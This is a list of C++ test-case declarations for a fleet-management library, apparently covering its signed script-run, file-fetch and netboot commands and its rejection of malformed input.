UPDRAFT_CASE(TstFleetLib, malformedEnvelopesAreRefusedWithoutCrashing)
UPDRAFT_CASE(TstFleetLib, runScriptRoundTrips)
UPDRAFT_CASE(TstFleetLib, runScriptRejectsBadScripts)
UPDRAFT_CASE(TstFleetLib, builderMakesScriptCommands)
UPDRAFT_CASE(TstFleetLib, fetchRoundTripsAndIsSigned)
UPDRAFT_CASE(TstFleetLib, fetchRejectsBadFiles)
UPDRAFT_CASE(TstFleetLib, builderMakesFetchCommands)
UPDRAFT_CASE(TstFleetLib, netbootRoundTripsAndIsSigned)
UPDRAFT_CASE(TstFleetLib, netbootRejectsBadProfiles)
UPDRAFT_CASE(TstFleetLib, builderMakesNetbootCommands)
UPDRAFT_CASE(TstFleetLib, profilesFilesReadAnswerFilesNextToThem)
